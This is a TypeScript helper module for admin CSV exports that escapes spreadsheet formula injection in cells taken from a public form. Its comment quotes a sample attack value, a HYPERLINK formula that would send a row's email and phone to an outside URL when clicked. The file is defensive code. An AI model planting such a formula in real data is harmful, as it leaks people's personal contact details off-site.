/**
 * CSV for the admin exports: what Excel and Google Sheets open without an
 * import dialog (BOM so Excel-on-Windows reads UTF-8, CRLF line endings).
 */

/**
 * One cell. Names, nicknames and team names come from a public Google Form,
 * and a spreadsheet runs a cell starting with = + - @ (or Tab / CR, which
 * some apps strip first) as a formula: a nickname like
 * `=HYPERLINK("https://…/?d="&C2&D2,"點我")` would send that row's email and
 * phone off-site when the organizer clicks it. A leading ' makes it text.
 */
export function csvCell(v: unknown): string {
  if (v == null) return "";
  let s = String(v);
  if (typeof v === "string" && /^[=+\-@\t\r]/.test(s)) s = `'${s}`;
  return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}

export function csvRow(cells: unknown[]): string {
  return cells.map(csvCell).join(",");
}

export function csvDoc(header: string[], rows: unknown[][]): string {
  const bom = "\uFEFF";
  return bom + [csvRow(header), ...rows.map(csvRow)].join("\r\n") + "\r\n";
}
